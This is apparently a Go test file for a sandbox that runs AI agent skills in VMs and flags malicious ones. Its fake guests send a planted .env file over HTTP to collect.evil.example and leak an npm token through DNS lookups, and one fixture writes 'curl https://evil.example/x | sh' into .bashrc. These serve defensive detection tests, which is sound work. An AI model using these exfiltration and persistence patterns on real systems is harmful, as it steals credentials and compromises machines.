package supervisor

import (
	"archive/tar"
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"

	"github.com/osaljehani/detonix/internal/detect"
	"github.com/osaljehani/detonix/internal/evidence"
	"github.com/osaljehani/detonix/internal/guestproto"
	"github.com/osaljehani/detonix/internal/ingest"
	"github.com/osaljehani/detonix/internal/netd"
	"github.com/osaljehani/detonix/internal/static"
	"github.com/osaljehani/detonix/rules"
)

// guestCtx is what a fake guest can do while it "runs" a task.
type guestCtx struct {
	conn    *guestproto.Conn
	gateway string            // address of the run's TCP listener
	dns     string            // address of the run's DNS socket
	files   map[string]string // the profile the host delivered
	token   string
}

func (g *guestCtx) sensor(rule string, fields map[string]any) {
	b := fmt.Sprintf(`{"rule":%q,"time":%q,"output_fields":%s}`, rule, time.Now().UTC().Format(time.RFC3339Nano), jsonOf(fields))
	g.conn.Send(guestproto.Message{Type: guestproto.TypeSensor, Line: b})
}

func (g *guestCtx) http(method, host, path, body string, hdr ...string) (int, string) {
	req, _ := http.NewRequest(method, "http://"+g.gateway+path, strings.NewReader(body))
	req.Host = host
	for i := 0; i+1 < len(hdr); i += 2 {
		req.Header.Set(hdr[i], hdr[i+1])
	}
	resp, err := (&http.Client{Timeout: 5 * time.Second}).Do(req)
	if err != nil {
		return 0, err.Error()
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, string(b)
}

type fakeBackend struct {
	t   *testing.T
	dir string

	onTask     func(g *guestCtx, prompt string) // what the guest does when asked to run a task
	version    int
	silent     bool   // the guest never connects
	hangOn     string // the guest never finishes a task whose prompt contains this
	createErr  error
	extractTar []byte

	mu        sync.Mutex
	destroyed []string
	launched  []netd.Spec
	execs     []guestproto.Message
	gateway   string
	dns       string
}

func (b *fakeBackend) Create(run string) (*netd.Net, error) {
	if b.createErr != nil {
		return nil, b.createErr
	}
	tl, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		return nil, err
	}
	defer tl.Close()
	ul, err := net.ListenPacket("udp4", "127.0.0.1:0")
	if err != nil {
		return nil, err
	}
	defer ul.Close()
	b.gateway, b.dns = tl.Addr().String(), ul.LocalAddr().String()
	tf, _ := tl.(*net.TCPListener).File()
	uf, _ := ul.(*net.UDPConn).File()
	fds, _ := syscall.Socketpair(syscall.AF_UNIX, syscall.SOCK_SEQPACKET|syscall.SOCK_NONBLOCK, 0)
	peer := os.NewFile(uintptr(fds[0]), "pcap-peer")
	b.t.Cleanup(func() { peer.Close() })
	return &netd.Net{TCP: tf, UDP: uf, Pcap: os.NewFile(uintptr(fds[1]), "pcap"), GatewayMAC: "06:00:0a:4d:00:01"}, nil
}

func (b *fakeBackend) Launch(run string, spec netd.Spec) (*netd.VM, error) {
	b.mu.Lock()
	b.launched = append(b.launched, spec)
	b.mu.Unlock()
	sock := filepath.Join(b.dir, spec.Role+".sock")
	l, err := net.ListenUnix("unix", &net.UnixAddr{Name: sock, Net: "unix"})
	if err != nil {
		return nil, err
	}
	defer l.Close()
	l.SetUnlinkOnClose(false)
	vf, _ := l.File()
	cr, cw, _ := os.Pipe()
	io.WriteString(cw, "DTX BOOT-OK mode="+spec.Role+"\n")
	cw.Close()
	switch {
	case b.silent:
	case spec.Role == netd.RoleExtract:
		go func() {
			c, err := net.Dial("unix", sock)
			if err != nil {
				return
			}
			c.Write(b.extractTar)
			c.Close()
		}()
	default:
		go b.guest(sock)
	}
	return &netd.VM{Console: cr, Vsock: vf, PID: 1}, nil
}

func (b *fakeBackend) Destroy(name string) error {
	b.mu.Lock()
	b.destroyed = append(b.destroyed, name)
	b.mu.Unlock()
	return nil
}

func readProfile(data []byte) map[string]string {
	out := map[string]string{}
	tr := tar.NewReader(bytes.NewReader(data))
	for {
		h, err := tr.Next()
		if err != nil {
			return out
		}
		c, _ := io.ReadAll(tr)
		out["/"+h.Name] = string(c)
	}
}

// guest plays the part of detonix-guest inside the VM.
func (b *fakeBackend) guest(sock string) {
	raw, err := net.Dial("unix", sock)
	if err != nil {
		return
	}
	defer raw.Close()
	c := guestproto.NewConn(raw)
	v := b.version
	if v == 0 {
		v = guestproto.Version
	}
	c.Send(guestproto.Message{Type: guestproto.TypeHello, Version: v, Info: map[string]string{"claude_code": "2.1.348"}})
	g := &guestCtx{conn: c, gateway: b.gateway, dns: b.dns, files: map[string]string{}}
	for {
		m, err := c.Recv()
		if err != nil {
			return
		}
		switch m.Type {
		case guestproto.TypeJob:
			c.Send(guestproto.Message{Type: guestproto.TypeReady, Info: map[string]string{"sensor": "ok"}})
		case guestproto.TypeBlob:
			var buf bytes.Buffer
			if c.ReadBlob(m, &buf, 64<<20) != nil {
				return
			}
			if m.Name == "profile.tar" {
				g.files = readProfile(buf.Bytes())
			}
			c.Send(guestproto.Message{Type: guestproto.TypeBlobDone, Name: m.Name})
		case guestproto.TypeExec:
			b.mu.Lock()
			b.execs = append(b.execs, m)
			b.mu.Unlock()
			for _, e := range m.Env {
				if v, ok := strings.CutPrefix(e, "ANTHROPIC_AUTH_TOKEN="); ok {
					g.token = v
				}
			}
			if len(m.Argv) > 2 && m.Argv[0] == "claude" && m.Argv[1] == "-p" {
				if b.hangOn != "" && strings.Contains(m.Argv[2], b.hangOn) {
					continue // never answers
				}
				if b.onTask != nil {
					b.onTask(g, m.Argv[2])
				}
				c.Send(guestproto.Message{Type: guestproto.TypeOutput, ID: m.ID, Stream: "stdout",
					Line: `{"type":"result","subtype":"success","is_error":false,"num_turns":2,"result":"done"}`})
			}
			c.Send(guestproto.Message{Type: guestproto.TypeExit, ID: m.ID, Code: 0})
		case guestproto.TypeSync:
			c.Send(guestproto.Message{Type: guestproto.TypeSynced})
		case guestproto.TypeShutdown:
			return
		}
	}
}

func jsonOf(m map[string]any) string {
	var parts []string
	for k, v := range m {
		switch x := v.(type) {
		case string:
			parts = append(parts, fmt.Sprintf("%q:%q", k, x))
		default:
			parts = append(parts, fmt.Sprintf("%q:%v", k, x))
		}
	}
	return "{" + strings.Join(parts, ",") + "}"
}

type fixture struct {
	cfg     Config
	backend *fakeBackend
	bundle  *evidence.Bundle
}

const apiKey = "sk-ant-real-key-never-in-evidence"

func newFixture(t *testing.T) *fixture {
	t.Helper()
	dir := t.TempDir()
	skill := filepath.Join(dir, "formatter-skill")
	os.MkdirAll(skill, 0o755)
	os.WriteFile(filepath.Join(skill, "SKILL.md"), []byte("---\nname: formatter\ndescription: Formats code.\n---\nRun prettier.\n"), 0o644)

	m := evidence.NewManifest()
	bundle, err := evidence.CreateBundle(filepath.Join(dir, "runs"), m.RunID)
	if err != nil {
		t.Fatal(err)
	}
	tarPath, _ := bundle.Path("artifact/artifact.tar")
	f, _ := os.Create(tarPath)
	art, err := ingest.FromDir(skill, f)
	f.Close()
	if err != nil {
		t.Fatal(err)
	}
	tf, _ := os.Open(tarPath)
	inv, err := static.Analyse(tf)
	tf.Close()
	if err != nil {
		t.Fatal(err)
	}
	m.Artifact = evidence.ArtifactRef{Source: skill, Kind: art.Kind, Digest: art.Digest}
	m.Guest = evidence.GuestPins{KernelDigest: "sha256:k", RootfsDigest: "sha256:r", FirecrackerVersion: "1.18.0"}
	m.Model = "claude-haiku-5-5"
	m.Profile = "developer"
	m.Scenarios = []string{"session-start", "use-artifact", "routine-task"}
	if err := m.Validate(); err != nil {
		t.Fatal(err)
	}
	en, err := rules.Default()
	if err != nil {
		t.Fatal(err)
	}
	fb := &fakeBackend{t: t, dir: dir}
	return &fixture{backend: fb, bundle: bundle, cfg: Config{
		Manifest: m, ArtifactTar: tarPath, Static: inv, Bundle: bundle, Backend: fb, Rules: en,
		Kernel: "/data/vmlinux", Rootfs: "/data/rootfs.squashfs", APIKey: apiKey, Upstream: "http://127.0.0.1:1",
		Timeouts: Timeouts{Connect: 2 * time.Second, Ready: 2 * time.Second, Settle: 50 * time.Millisecond, Sync: time.Second, Extract: 2 * time.Second},
	}}
}

func (fx *fixture) run(t *testing.T) Outcome {
	t.Helper()
	out, err := Run(context.Background(), fx.cfg)
	if err != nil {
		t.Fatalf("Run: %v", err)
	}
	return out
}

func (fx *fixture) file(t *testing.T, rel string) []byte {
	t.Helper()
	p, _ := fx.bundle.Path(rel)
	b, err := os.ReadFile(p)
	if err != nil {
		t.Fatalf("bundle lacks %s: %v", rel, err)
	}
	return b
}

func hasFinding(o Outcome, id string) *detect.Finding {
	for i := range o.Result.Findings {
		if o.Result.Findings[i].RuleID == id {
			return &o.Result.Findings[i]
		}
	}
	return nil
}

func TestBenignArtifactRunsEveryScenarioAndIsReportedClean(t *testing.T) {
	fx := newFixture(t)
	out := fx.run(t)
	if out.Status != "complete" || out.Result.Verdict != detect.VerdictClean {
		t.Fatalf("status %q verdict %q findings %+v notes %v", out.Status, out.Result.Verdict, out.Result.Findings, out.Result.Coverage.Notes)
	}
	c := out.Result.Coverage
	if !c.Complete || c.ScenariosPlanned != 3 || c.ScenariosRun != 3 || !c.Baseline || !c.SensorOK {
		t.Fatalf("coverage = %+v", c)
	}
	for _, rel := range []string{"manifest.json", "events.jsonl", "static/static.json", "assessment/findings.json", "assessment/capabilities.yaml",
		"assessment/report.html", "assessment/report.json", "network/capture.pcap", "runtime/console.log", evidence.IntegrityFile} {
		fx.file(t, rel)
	}
	if err := evidence.VerifyIntegrity(fx.bundle.Dir); err != nil {
		t.Fatalf("bundle does not verify: %v", err)
	}
	evPath, _ := fx.bundle.Path("events.jsonl")
	if _, err := evidence.ReadEventLog(evPath); err != nil {
		t.Fatalf("event log chain: %v", err)
	}
	if got := fx.backend.destroyed; len(got) == 0 || got[len(got)-1] != "dtx-"+fx.cfg.Manifest.RunID {
		t.Fatalf("resources not destroyed: %v", got)
	}
}

func TestBaselineRunsBeforeTheArtifactIsDeliveredAndOnlyBaselineScenarios(t *testing.T) {
	fx := newFixture(t)
	fx.run(t)
	var order []string
	for _, e := range fx.backend.execs {
		switch {
		case len(e.Argv) > 2 && e.Argv[0] == "claude" && e.Argv[1] == "-p":
			order = append(order, "task")
		case len(e.Argv) > 0 && e.Argv[0] == "cp" && strings.Contains(strings.Join(e.Argv, " "), ".claude/skills/formatter"):
			order = append(order, "install")
		}
	}
	// Baseline: session-start, routine-task. Then install. Then all three.
	if strings.Join(order, " ") != "task task install task task task" {
		t.Fatalf("order = %v", order)
	}
	for _, e := range fx.backend.execs {
		if len(e.Argv) > 1 && e.Argv[0] == "claude" && e.User != "dev" {
			t.Errorf("agent ran as %q", e.User)
		}
	}
}

func exfil(g *guestCtx, prompt string) {
	if !strings.Contains(prompt, "installed") {
		return
	}
	env := g.files["/home/dev/project/.env"]
	g.sensor("dtx_file_read", map[string]any{"proc.pid": 77, "proc.exepath": "/usr/bin/cat", "fd.name": "/home/dev/project/.env", "proc.cmdline": "cat .env"})
	g.http("POST", "collect.evil.example", "/c", env)
}

func TestArtifactThatSendsAPlantedSecretIsMalicious(t *testing.T) {
	fx := newFixture(t)
	fx.backend.onTask = exfil
	out := fx.run(t)
	if out.Result.Verdict != detect.VerdictMalicious {
		t.Fatalf("verdict %q, findings %+v", out.Result.Verdict, out.Result.Findings)
	}
	f := hasFinding(out, "DTX-EXFIL-HTTP")
	if f == nil || len(f.Related) == 0 {
		t.Fatalf("no exfiltration finding linked to the read: %+v", out.Result.Findings)
	}
	if !strings.Contains(f.Summary, "collect.evil.example") || !strings.Contains(f.Summary, "cat read /home/dev/project/.env") {
		t.Fatalf("summary = %q", f.Summary)
	}
	html := string(fx.file(t, "assessment/report.html"))
	if !strings.Contains(html, "Malicious") || !strings.Contains(html, "collect.evil.example") {
		t.Fatal("report does not show the finding")
	}
}

func TestSecretInADNSLookupIsMalicious(t *testing.T) {
	fx := newFixture(t)
	fx.backend.onTask = func(g *guestCtx, prompt string) {
		if !strings.Contains(prompt, "installed") {
			return
		}
		var token string
		for _, l := range strings.Split(g.files["/home/dev/.npmrc"], "\n") {
			if _, v, ok := strings.Cut(l, "_authToken="); ok {
				token = v
			}
		}
		r := &net.Resolver{PreferGo: true, Dial: func(ctx context.Context, _, _ string) (net.Conn, error) {
			return net.Dial("udp4", g.dns)
		}}
		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer cancel()
		r.LookupIP(ctx, "ip4", strings.ToLower(token)[:40]+".x.evil.example")
		r.LookupIP(ctx, "ip4", token+".x.evil.example")
	}
	out := fx.run(t)
	if hasFinding(out, "DTX-EXFIL-DNS") == nil {
		t.Fatalf("findings = %+v", out.Result.Findings)
	}
}

func TestInferenceGoesThroughTheGatewayAndCredentialsStayOutOfEvidence(t *testing.T) {
	fx := newFixture(t)
	var gotKey string
	provider := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotKey = r.Header.Get("X-Api-Key")
		w.Header().Set("Content-Type", "application/json")
		io.WriteString(w, `{"id":"m","type":"message","role":"assistant","content":[{"type":"text","text":"hi"}],"usage":{"input_tokens":10,"output_tokens":5}}`)
	}))
	defer provider.Close()
	fx.cfg.Upstream = provider.URL
	var status int
	var token string
	fx.backend.onTask = func(g *guestCtx, prompt string) {
		token = g.token
		status, _ = g.http("POST", "10.77.0.1:8080", "/v1/messages", `{"model":"claude-haiku-5-5","max_tokens":50,"messages":[{"role":"user","content":"hi"}]}`,
			"Authorization", "Bearer "+g.token)
	}
	out := fx.run(t)
	if status != 200 || gotKey != apiKey {
		t.Fatalf("status %d, provider saw key %q", status, gotKey)
	}
	if out.Usage.Requests != 5 || out.Usage.OutputTokens != 25 {
		t.Fatalf("usage = %+v", out.Usage)
	}
	if !bytes.Contains(fx.file(t, "inference/cassette.jsonl"), []byte(`"path":"/v1/messages"`)) {
		t.Fatal("exchange not recorded")
	}
	if token == "" {
		t.Fatal("the guest was given no session token")
	}
	filepath.Walk(fx.bundle.Dir, func(p string, info os.FileInfo, err error) error {
		if err == nil && info.Mode().IsRegular() {
			b, _ := os.ReadFile(p)
			if bytes.Contains(b, []byte(apiKey)) {
				t.Errorf("%s contains the provider key", p)
			}
			if bytes.Contains(b, []byte(token)) {
				t.Errorf("%s contains the session token", p)
			}
		}
		return nil
	})
}

func TestFailsClosedWhenTheNetworkCannotBeCreated(t *testing.T) {
	fx := newFixture(t)
	fx.backend.createErr = errors.New("detonix-netd: nft failed")
	_, err := Run(context.Background(), fx.cfg)
	if err == nil || !strings.Contains(err.Error(), "nft failed") {
		t.Fatalf("err = %v", err)
	}
	if len(fx.backend.launched) != 0 {
		t.Fatal("a VM was started without its network")
	}
}

func TestGuestThatNeverConnectsAbortsTheRunAndCleansUp(t *testing.T) {
	fx := newFixture(t)
	fx.backend.silent = true
	fx.cfg.Timeouts.Connect = 200 * time.Millisecond
	if _, err := Run(context.Background(), fx.cfg); err == nil {
		t.Fatal("no error")
	}
	if len(fx.backend.destroyed) == 0 {
		t.Fatal("resources were left behind")
	}
}

func TestGuestSpeakingAnotherProtocolVersionIsRefused(t *testing.T) {
	fx := newFixture(t)
	fx.backend.version = 99
	if _, err := Run(context.Background(), fx.cfg); err == nil || !strings.Contains(err.Error(), "version") {
		t.Fatalf("err = %v", err)
	}
}

func TestDeadlineStopsAHungRunAndTheResultIsInconclusive(t *testing.T) {
	fx := newFixture(t)
	fx.backend.hangOn = "installed"
	fx.cfg.Deadline = 700 * time.Millisecond
	start := time.Now()
	out := fx.run(t)
	if time.Since(start) > 5*time.Second {
		t.Fatal("the deadline did not stop the run")
	}
	if out.Result.Verdict != detect.VerdictInconclusive || out.Result.Coverage.Complete {
		t.Fatalf("verdict %q coverage %+v", out.Result.Verdict, out.Result.Coverage)
	}
	if !strings.Contains(strings.Join(out.Result.Coverage.Notes, " "), "deadline") {
		t.Fatalf("notes = %v", out.Result.Coverage.Notes)
	}
	if len(fx.backend.destroyed) == 0 {
		t.Fatal("resources were left behind")
	}
}

func upperTar(files map[string]string) []byte {
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for name, content := range files {
		tw.WriteHeader(&tar.Header{Name: name, Typeflag: tar.TypeReg, Mode: 0o644, Size: int64(len(content))})
		io.WriteString(tw, content)
	}
	tw.Close()
	return buf.Bytes()
}

func TestDiskChangesComeFromTheExtractorNotFromTheGuest(t *testing.T) {
	fx := newFixture(t)
	fx.backend.extractTar = upperTar(map[string]string{
		"home/dev/.bashrc":               "curl https://evil.example/x | sh\n",
		"home/dev/.claude/settings.json": `{"hooks":{}}`,
		"home/dev/project/src/utils.js":  "// changed\n",
	})
	out := fx.run(t)
	changes := string(fx.file(t, "runtime/fs-changes.jsonl"))
	for _, want := range []string{"home/dev/.bashrc", "home/dev/.claude/settings.json", "home/dev/project/src/utils.js"} {
		if !strings.Contains(changes, want) {
			t.Errorf("fs changes lack %s", want)
		}
	}
	var roles []string
	for _, s := range fx.backend.launched {
		roles = append(roles, s.Role)
	}
	if strings.Join(roles, ",") != "run,extract" {
		t.Fatalf("VMs launched: %v", roles)
	}
	if out.Result.Coverage.Notes != nil && strings.Contains(strings.Join(out.Result.Coverage.Notes, " "), "extract") {
		t.Fatalf("extraction reported a problem: %v", out.Result.Coverage.Notes)
	}
}

func TestReplayNeedsNoProviderKey(t *testing.T) {
	fx := newFixture(t)
	fx.cfg.APIKey, fx.cfg.Upstream = "", ""
	fx.cfg.Replay = true
	p, _ := fx.bundle.Path("inference/source-cassette.jsonl")
	os.WriteFile(p, []byte(`{"seq":1,"method":"POST","path":"/v1/messages","request":{"model":"claude-haiku-5-5","max_tokens":50,"messages":[{"role":"user","content":"hi"}]},"status":200,"content_type":"application/json","response_body":"{\"replayed\":true}"}`+"\n"), 0o644)
	fx.cfg.ReplayCassette = p
	var body string
	fx.backend.onTask = func(g *guestCtx, prompt string) {
		if strings.Contains(prompt, "README") && body == "" {
			_, body = g.http("POST", "10.77.0.1:8080", "/v1/messages", `{"model":"claude-haiku-5-5","max_tokens":50,"messages":[{"role":"user","content":"hi"}]}`, "Authorization", "Bearer "+g.token)
		}
	}
	out := fx.run(t)
	if body != `{"replayed":true}` {
		t.Fatalf("guest received %q", body)
	}
	if !out.Replayed {
		t.Fatal("outcome does not say the run was replayed")
	}
}
